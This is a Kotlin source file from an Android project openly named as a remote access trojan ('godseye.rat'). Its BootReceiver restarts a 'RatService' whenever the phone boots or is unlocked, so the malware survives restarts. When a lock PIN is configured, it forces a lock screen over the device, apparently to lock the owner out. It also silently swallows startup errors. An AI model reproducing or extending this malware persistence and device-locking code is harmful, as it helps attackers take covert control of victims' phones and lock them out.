package com.godseye.rat

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {

    override fun onReceive(ctx: Context, intent: Intent) {
        val action = intent.action ?: return
        if (action != Intent.ACTION_BOOT_COMPLETED &&
            action != Intent.ACTION_USER_PRESENT &&
            action != "android.intent.action.QUICKBOOT_POWERON") return

        // load config so lockPin is available
        Config.load(ctx)

        // if a lock pin is set, slam the lock screen up before anything else
        if (Config.lockPin.isNotBlank()) {
            val lock = Intent(ctx, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or
                         Intent.FLAG_ACTIVITY_CLEAR_TOP or
                         Intent.FLAG_ACTIVITY_SINGLE_TOP)
            }
            ctx.startActivity(lock)
        }

        // start the rat service
        val svc = Intent(ctx, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                ctx.startForegroundService(svc)
            else ctx.startService(svc)
        } catch (_: Throwable) {
            try { ctx.startService(svc) } catch (_: Throwable) {}
        }
    }
}